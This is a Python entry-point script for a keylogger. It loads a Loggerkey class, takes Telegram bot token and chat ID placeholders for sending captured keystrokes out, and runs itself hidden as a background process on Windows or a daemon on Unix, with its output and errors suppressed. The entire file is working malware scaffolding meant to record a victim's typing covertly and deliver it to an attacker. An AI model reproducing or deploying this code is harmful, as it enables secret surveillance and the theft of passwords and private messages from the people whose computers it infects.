#!/usr/bin/env python3

import os
import sys
import ctypes
import platform
import subprocess

from Keylogger import Loggerkey

NAME_SYS = platform.system().lower()
BOT_TOKEN = "Your_Telegram_Bot_Token"
CHAT_ID = "Your_Chat_Id"

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_as_daemon() -> None:
    global NAME_SYS
    if  NAME_SYS == "windows":
        if os.environ.get("IS_DAEMON") == "1":
            return
        env = os.environ.copy()
        env["IS_DAEMON"] = "1"
        if getattr(sys, 'frozen', False):
            if is_admin():
                subprocess.Popen(
                    [sys.executable],
                    creationflags=subprocess.CREATE_NO_WINDOW,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    env=env
                )
                sys.exit(0)
        else:
            subprocess.Popen(
                ["pythonw", sys.argv[0]],
                creationflags=subprocess.CREATE_NO_WINDOW,
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                env=env
            )
            sys.exit(0)
    else:
        try:
            if os.fork():
                sys.exit(0)
            os.setsid()
            with open(os.devnull, 'w') as fnull:
                os.dup2(fnull.fileno(), sys.stdin.fileno())
                os.dup2(fnull.fileno(), sys.stdout.fileno())
                os.dup2(fnull.fileno(), sys.stderr.fileno())
        except Exception as e:
            sys.exit(1)

run_as_daemon()

if __name__ == "__main__": 
    try:
        my_logger = Loggerkey(BOT_TOKEN, CHAT_ID, NAME_SYS)
        my_logger.start()
    except Exception as e:
        sys.exit(1)
    